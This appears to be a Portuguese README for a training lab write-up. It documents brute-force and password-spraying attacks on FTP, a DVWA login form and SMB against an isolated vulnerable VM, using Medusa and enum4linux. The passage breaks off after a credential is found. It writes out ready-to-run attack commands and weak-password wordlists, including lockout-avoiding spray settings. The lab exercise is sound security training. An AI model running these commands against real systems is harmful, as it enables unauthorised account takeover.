# 🛡️ Auditoria de Segurança e Testes de Força Bruta com Kali Linux e Medusa

> **Aviso Legal (Disclaimer):** Todos os testes, comandos e evidências documentados neste repositório foram executados exclusivamente em um **ambiente virtual isolado e controlado** disponibilizado pela plataforma **DIO (Digital Innovation One)** para fins estritamente educacionais e de aprendizado em Segurança da Informação. Nunca utilize essas técnicas contra sistemas sem autorização prévia e formal.

---

## 📋 Sobre o Projeto

Este repositório documenta a prática de auditoria de credenciais e análise de vulnerabilidades de autenticação em múltiplos serviços de rede (**FTP**, **Aplicações Web / DVWA** e **SMB**), utilizando o **Kali Linux** e a ferramenta **Medusa**.

### 🎯 Objetivos Alcançados
- Compreender o funcionamento de ataques de força bruta (*Brute Force*) e pulverização de senhas (*Password Spraying*).
- Configurar e executar auditorias automatizadas com **Medusa**, **Enum4linux** e **Smbclient**.
- Identificar fragilidades em políticas de senhas e mecanismos de autenticação expostos.
- Propor medidas técnicas de mitigação e endurecimento (*hardening*) para cada protocolo testado.

---

## 🛠️ Ambiente e Ferramentas Utilizadas

| Componente | Especificação / Função |
| :--- | :--- |
| **Sistema Atacante** | Kali Linux (Ambiente Virtualizado) |
| **Alvo Controlado** | Máquina Virtual Linux vulnerável (`192.168.36.3`) com FTP, DVWA e Samba |
| **Medusa** | Ferramenta modular e paralela para auditoria de força bruta de autenticação |
| **Enum4linux** | Utilitário para enumeração de usuários, grupos e compartilhamentos SMB |
| **Smbclient** | Cliente para validação e acesso a compartilhamentos de rede SMB/CIFS |

---

## 🚀 Passo a Passo da Execução

### 1. Criação das Wordlists Personalizadas

Para os testes iniciais nos serviços FTP e Web, foram geradas listas customizadas contendo usuários padrão e senhas fracas comuns em ambientes legados:

```bash
echo -e "user\nmsfadmin\nadmin\nroot\nadmin123\nadminadmin\nuseradmin\nUser\nAdmin\nUserAdmin" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin\nAdmin123\nUser123" > pass.txt

### 2. Auditoria no Serviço FTP
medusa -h 192.168.36.3 -U users.txt -P pass.txt -M ftp -t 6

### 3. Auditoria em Formulário Web (DVWA)
medusa -h 192.168.36.3 -U users.txt -P pass.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post" -t 6

*Parâmetros críticos:
DIR: Caminho relativo do endpoint de autenticação.
FORM: Estrutura exata dos campos enviados na requisição HTTP POST.
DENY-SIGNAL: String presente na resposta HTML quando a autenticação falha.

### 4. Enumeração SMB e Password Spraying
enum4linux -a 192.168.36.3 | tee enum4_output.txt

*Com base nos usuários enumerados, foram criadas listas específicas para realizar uma técnica de Password Spraying (testando poucas senhas contra múltiplos usuários para reduzir ruído e evitar bloqueios):

echo -e "user\nmsadmin\nservice\nmsfadmin\nuseradmin\nUser\nAdmin\nUserAdmin" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin\nAdmin123\nUser123" > senhas_spray.txt

medusa -h 192.168.36.3 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

*Após a validação da credencial msfadmin, listaram-se os compartilhamentos disponíveis na rede: